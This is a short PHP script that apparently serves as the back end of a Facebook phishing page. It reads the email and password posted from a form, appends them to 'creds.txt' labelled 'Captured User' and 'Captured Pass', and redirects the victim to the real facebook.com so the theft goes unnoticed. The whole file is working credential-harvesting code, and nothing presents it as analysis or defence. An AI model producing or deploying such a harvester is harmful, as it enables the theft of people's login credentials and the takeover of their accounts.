<?php
// Open the text file you created manually
$file = fopen("creds.txt", "a");

// Gather the data from the form fields
$email = $_POST['email'] ?? 'No Email';
$password = $_POST['password'] ?? 'No Password';

// Format the entry cleanly
$dataEntry = "Captured User: " . $email . " | Captured Pass: " . $password . "\n-------------------------\n";

// Write the entry into the text file
fwrite($file, $dataEntry);

// Close the file stream
fclose($file);

// Redirect to the live official site
header("Location: https://facebook.com");
exit;
?>
